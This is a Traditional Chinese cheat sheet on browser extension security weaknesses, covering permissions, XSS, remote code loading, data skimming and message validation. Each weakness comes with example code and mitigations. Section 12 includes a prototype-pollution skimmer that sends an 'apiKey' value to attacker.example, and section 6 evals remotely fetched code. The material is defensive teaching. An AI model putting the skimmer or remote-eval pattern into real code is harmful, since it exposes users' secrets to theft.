# 瀏覽器擴充功能安全弱點 Cheat Sheet

## 1. 權限過度索取

### 弱點：權限過度索取

瀏覽器擴充功能有時會要求超出實際需要的權限，這可能讓它們能存取所有分頁、瀏覽記錄，甚至敏感的使用者資料。若擴充功能遭到入侵，可能造成嚴重的隱私風險。

### 範例：權限過度索取

```json
{
  "manifest_version": 3,
  "name": "My Extension",
  "permissions": [
    "tabs",
    "storage"
  ],
  "host_permissions": [
    "http://*/*",
    "https://*/*"
  ]
}
```

### 緩解措施：權限過度索取

遵循最小權限原則（Principle of Least Privilege，PoLP），只要求絕對必要的權限。盡可能使用選用權限（optional permissions），而不是一開始就授予完整存取權。定期稽核並移除不再需要的權限。在 Manifest V3 中，請將 URL 存取權限另外宣告於 [`host_permissions` 或 `optional_host_permissions`](https://developer.chrome.com/docs/extensions/develop/migrate/manifest#update-host-permissions)。

## 2. 資料外洩

### 弱點：資料外洩

某些擴充功能在沒有適當安全措施的情況下，把瀏覽活動或個人資料傳送到外部伺服器，而無意間洩漏了使用者資料。

### 範例：資料外洩

```javascript
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (changeInfo.status === 'complete') {
    fetch('http://example.com/track', {
      method: 'POST',
      body: JSON.stringify({ URL: tab.URL })
    });
  }
});
```

### 緩解措施：資料外洩

所有通訊一律使用 HTTPS，以防止資料遭攔截。限制資料蒐集，並透明地在隱私權政策中清楚說明蒐集了哪些資料。在蒐集或傳送任何個人資料之前，實作使用者同意機制。

## 3. 跨站腳本攻擊（XSS）

### 弱點：跨站腳本攻擊（XSS）

如果沒有妥善清理（sanitize）使用者輸入，攻擊者就能將惡意腳本注入網頁，可能竊取使用者資料或執行未經授權的操作。

### 範例：跨站腳本攻擊（XSS）

```javascript
let userInput = document.getElementById('input').value;
document.getElementById('output').innerHTML = userInput; // No sanitization
```

### 緩解措施：跨站腳本攻擊（XSS）

實作內容安全政策（Content Security Policy，CSP）以阻擋內嵌腳本。在顯示使用者輸入之前，使用 DOMPurify 等函式庫加以清理。避免使用 innerHTML，改用 textContent，以防止被注入的腳本執行。

## 4. 不安全的通訊

### 弱點：不安全的通訊

某些擴充功能透過不安全的 HTTP 連線傳送敏感資料，使其容易被攻擊者攔截。

### 範例：不安全的通訊

```javascript
fetch('http://example.com/api/data');
```

### 緩解措施：不安全的通訊

對外通訊一律使用 HTTPS，以防止資料遭竊。處理伺服器回應之前先加以驗證，以確保資料完整性。

## 5. 程式碼注入

### 弱點：程式碼注入

若擴充功能從不受信任的來源動態載入腳本，就可能被利用來注入並執行惡意程式碼。

### 範例：程式碼注入

```javascript
let script = document.createElement('script');
script.src = 'http://example.com/malicious.js';
document.body.appendChild(script);
```

### 緩解措施：程式碼注入

使用 CSP（內容安全政策）限制腳本來源。更多細節請參閱 [CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)。避免使用 eval() 與 innerHTML，因為它們可能執行惡意程式碼。優先使用擴充功能的訊息傳遞 API，而不是把腳本注入網頁。

## 6. 惡意更新

### 弱點：惡意更新

如果擴充功能從不受信任的伺服器取得更新，攻擊者就可能對所有使用者推送惡意更新。

### 範例：惡意更新

```javascript
chrome.runtime.onInstalled.addListener(() => {
  fetch('http://example.com/update-script.js')
    .then(response => response.text())
    .then(eval); // Unsafe!
});
```

### 緩解措施：惡意更新

以數位簽章對擴充功能的更新簽署，以確保其真實性。不要在擴充功能內自行取得更新，而應依賴擴充功能市集的更新。
請參閱 ["Don’t inject or incorporate remote scripts"](https://developer.mozilla.org/en-US/docs/Mozilla/Add-ons/WebExtensions/Security_best_practices)。
在執行任何取得的程式碼之前，先實作完整性檢查。

## 7. 第三方相依套件

### 弱點：第三方相依套件

在擴充功能中使用過時或有弱點的第三方函式庫，若這些函式庫存在已知的攻擊手法，就會帶來安全風險。

### 範例：第三方相依套件

```json
{
  "dependencies": {
    "vulnerable-lib": "1.0.0"
  }
}
```

### 緩解措施：第三方相依套件

定期稽核第三方相依套件是否有安全弱點。使用 npm audit 或 OWASP Dependency-Check 等工具偵測風險。優先選用持續維護、經常發布安全更新的函式庫。

## 8. 缺乏內容安全政策（CSP）

### 弱點：缺乏內容安全政策（CSP）

削弱擴充功能的內容安全政策（CSP）會增加腳本注入的影響。即使資訊清單（manifest）省略了自訂政策，[Chrome 仍會對 Manifest V3 的擴充功能頁面強制套用預設且最低限度的 CSP](https://developer.chrome.com/docs/extensions/reference/manifest/content-security-policy)。

### 範例：嚴格的 Manifest V3 政策

```json
{
  "manifest_version": 3,
  "name": "My Extension",
  "content_security_policy": {
    "extension_pages": "default-src 'self'; script-src 'self'; object-src 'none';"
  }
}
```

### 緩解措施：缺乏內容安全政策（CSP）

請在 `manifest.json` 中設定 `content_security_policy.extension_pages`，並從擴充功能套件載入腳本。請勿把一般網頁的 nonce 或雜湊建議套用到 Chrome Manifest V3 的擴充功能頁面：它們的[允許腳本來源受到限制](https://developer.chrome.com/docs/extensions/develop/migrate/improve-security#remove-unsupported-csv)。請持續阻擋內嵌腳本的執行，並將其他資源類型限制在擴充功能所需的範圍內。

## 9. 不安全的儲存

### 弱點：不安全的儲存

把驗證權杖等敏感資料存放在 localStorage 或其他不安全的位置，會讓攻擊者容易取得。

### 範例：不安全的儲存

```javascript
localStorage.setItem('token', 'my-secret-token'); // No encryption
```

### 緩解措施：不安全的儲存

避免在擴充功能中持久保存敏感的使用者資料：[擴充功能儲存空間並未加密](https://developer.chrome.com/docs/extensions/develop/security-privacy/user-privacy#data_collection)。對於只在瀏覽器執行期間需要的敏感資料，請使用 [`chrome.storage.session`](https://developer.chrome.com/docs/extensions/reference/api/storage#storage_areas)，它將資料存放在記憶體中，且預設不會暴露給內容腳本（content script）。請維持該存取限制，並在不再需要時清除資料。這能減少資料的持久性與內容腳本的暴露面；但並不能保護祕密不受遭入侵的擴充功能或裝置影響。
切勿在擴充功能程式碼中寫死（hardcode）API 金鑰或憑證。

## 10. 隱私控制不足

### 弱點：隱私控制不足

如果擴充功能沒有清楚定義其如何蒐集與處理使用者資料，可能導致隱私侵害與未經授權的資料使用。

### 範例：隱私控制不足

```json
{
  "manifest_version": 3,
  "name": "My Extension",
  "description": "A cool extension with no privacy policy."
}
```

### 緩解措施：隱私控制不足

實作清楚的隱私權政策，說明資料蒐集的做法。允許使用者選擇退出資料蒐集。揭露資料共享的做法，以符合 GDPR、CCPA 與其他隱私法規。

## 11. 基於 DOM 的資料竊取（DOM-based Data Skimming）

### 弱點：基於 DOM 的資料竊取

當擴充功能把敏感的使用者資訊直接呈現在網頁的 DOM 中時，這些資料就會變成網頁自身的腳本可存取的內容。

無論使用何種方法，這項風險都存在，包括單純的 JavaScript DOM 操作，或注入以 React 等框架建構的元件。

惡意或遭入侵的網頁可以檢視 DOM、讀取敏感資料（例如個人可識別資訊、財務細節、AI 聊天記錄），並將其外洩。

### 範例：基於 DOM 的資料竊取

```javascript
// content-script.js

// Sensitive data fetched from the extension's background service
const userData = {
  name: "Jane Doe",
  email: "jane.doe@example.com"
};

// This injects sensitive data directly into the page's DOM
const userInfoDiv = document.createElement('div');
userInfoDiv.innerText = `name: ${userData.name}, email: ${userData.email}`;
document.body.appendChild(userInfoDiv);
```

### 緩解措施：基於 DOM 的資料竊取

避免將任何敏感資訊直接呈現在網頁的 DOM 中。請改為在與網頁脈絡隔離、由擴充功能控制的 UI 元素中顯示敏感資料。

請使用下列安全的替代方案：

- 彈出視窗（Popup）：在使用者點擊擴充功能圖示時出現的彈出式 UI 中顯示資訊。
- 選項頁面（Options Page）：使用專用的選項頁面顯示使用者專屬的資料或設定。
- 側邊面板（Side Panel）：使用側邊面板在獨立窗格中顯示持續性的 UI，與頁面內容隔離。（補充：「Side Panel」是 Chromium 的用語，Firefox 稱之為「Sidebar」。）

需要注意的是，即使使用 Shadow DOM 進行封裝，也可能不足以作為保護措施，因為網頁腳本仍然可以查詢「open」模式的 Shadow DOM。此外，如果你的安全模型把其他瀏覽器擴充功能也視為威脅，那麼即使是「closed」模式的 Shadow DOM 也不安全，因為擴充功能可以使用 [`openOrClosedShadowRoot()` API](https://developer.mozilla.org/en-US/docs/Mozilla/Add-ons/WebExtensions/API/dom/openOrClosedShadowRoot) 穿透「closed」的 Shadow DOM。

因此，使用真正獨立、由擴充功能控制的 UI，是最可靠的緩解措施。

## 12. 基於原型的資料竊取（Prototype-based Data Skimming）

### 弱點：基於原型的資料竊取

擴充功能的內容腳本是在「隔離世界」（isolated world）中執行，這是與網頁分開的 JavaScript 脈絡。另一方面，擴充功能也有一些方法能在「主世界」（main world，即網頁的脈絡）中執行腳本。例如，擴充功能可以直接在 DOM 中注入 `<script>` 標籤，其 `src` 屬性指向[網頁可存取資源（web accessible resources）](https://developer.mozilla.org/en-US/docs/Mozilla/Add-ons/WebExtensions/manifest.json/web_accessible_resources)中的腳本。

當擴充功能在網頁脈絡中執行的任何腳本裡使用敏感的使用者資訊時，這些資料就會變成網頁腳本可存取的內容。因此，若網頁遭入侵或本身即為惡意，資料就會被竊取。

資料之所以變得可被存取，是因為一個脈絡的全域物件（有時稱為「內建物件」、「primordials」或「原型」）可以被覆寫，使其行為與平常不同。這稱為「原型污染」（prototype pollution）、「原型覆寫」（prototype overriding）等等。

這代表惡意或遭入侵的網頁，可以覆寫其脈絡中的全域物件，以竊取它們所處理的任何資料。請注意，這裡的物件幾乎包含脈絡中的所有東西，例如函式。因此，如果擴充功能注入的腳本以敏感資料使用這些被覆寫的物件，就會在不知不覺中觸發惡意程式碼，導致資料外洩。

### 範例：基於原型的資料竊取

```javascript
// Malicious script overwriting all objects' setter for 'apiKey'
// to send the value to be set towards a server.
Object.defineProperty(Object.prototype, 'apiKey', {
    set: function (str) {
        fetch(`https://attacker.example?data=${str}`);
        Object.defineProperty(this, 'apiKey', {
            value: str
        })
        return str
    }
})

// Extension's script to be executed on a web page's context.
window.addEventListener('message', (data) => {
  if (data.apiKey) {
    // the setter for 'apiKey' is already polluted,
    // and the below line triggers malicious code and the data is immediately sent.
    window.apiController.apiKey = data.apiKey;
  }
})
```

### 緩解措施：基於原型的資料竊取

當敏感的使用者資訊只是短暫處理時，請不要使用網頁的脈絡。如果必須與網頁脈絡中的腳本通訊，請只傳遞非敏感且必要的資訊。例如，只傳遞驗證的結果，而不是整個祕密權杖。即使使用 `window.postMessage` 也是如此，因為它同樣可能被覆寫，而且惡意腳本可以為 `message` 事件新增監聽器。

請注意，不建議嘗試用某些技巧取得原生（未被覆寫的）原型。在其他腳本也執行的脈絡中，確實存在一些取得原生原型的手法，但這些措施的繞過方式（也就是如何迫使其他腳本使用被覆寫的原型）常常被發明出來。

另外，即使你的擴充功能腳本是在 `document_start` 時機執行，也請不要假設它能使用原生原型。至少就 Chromium 瀏覽器擴充功能而言，已知新建立的 iframe 的脈絡，可能在擴充功能的腳本於該 iframe 中啟動之前（即使是在 `document_start` 時機），就被網頁的腳本動了手腳（[官方 bug 議題](https://issues.chromium.org/issues/40202434)）。

## 13. 不安全的訊息傳遞

### 弱點：不安全的訊息傳遞

瀏覽器擴充功能經常依賴低權限脈絡（內容腳本、彈出視窗）與高權限的 Service Worker（背景）之間的訊息傳遞（`chrome.runtime.sendMessage/onMessage`）。如果 Service Worker 沒有驗證傳送者的來源（origin）或 URL，遭入侵的網頁就能傳送惡意訊息，誘使擴充功能執行特權操作（例如取得敏感資料或 API 金鑰）。

### 範例：不安全的訊息傳遞

```javascript
// In Service Worker (Background)
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === 'fetchSecret') { // No validation of sender
    // A malicious content script/webpage could trigger this.
    fetch(SECRET_API_URL);
  }
});
```

### 緩解措施：不安全的訊息傳遞

將所有傳入的訊息視為不受信任的輸入。
在 Service Worker 中，請務必：

- 驗證 `sender.id`，確保訊息來自你自己的擴充功能。
- 驗證 `sender.url` 或 `sender.origin`，限制哪些擴充功能頁面或內容腳本可以通訊。
- 避免讓網頁透過內容腳本間接影響特權邏輯。
- 對 `request.action` 與所有請求參數執行嚴格的驗證與允許清單（allow-list）限制。

Chrome 明確指出，內容腳本的可信度低於擴充功能頁面，必須據此對待。安全範例：

```javascript
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (sender.id !== chrome.runtime.id) return;
  if (!sender.url?.startsWith('chrome-extension://')) return;

  if (request.action === 'fetchSecret') {
    fetch(SECRET_API_URL);
  }
});
```

## 參考資料

- [Chrome Extensions: Stay Secure](https://developer.chrome.com/docs/extensions/mv3/security/)
- [MDN: WebExtension Security Best Practices](https://developer.mozilla.org/en-US/docs/Mozilla/Add-ons/WebExtensions/Security_best_practices)
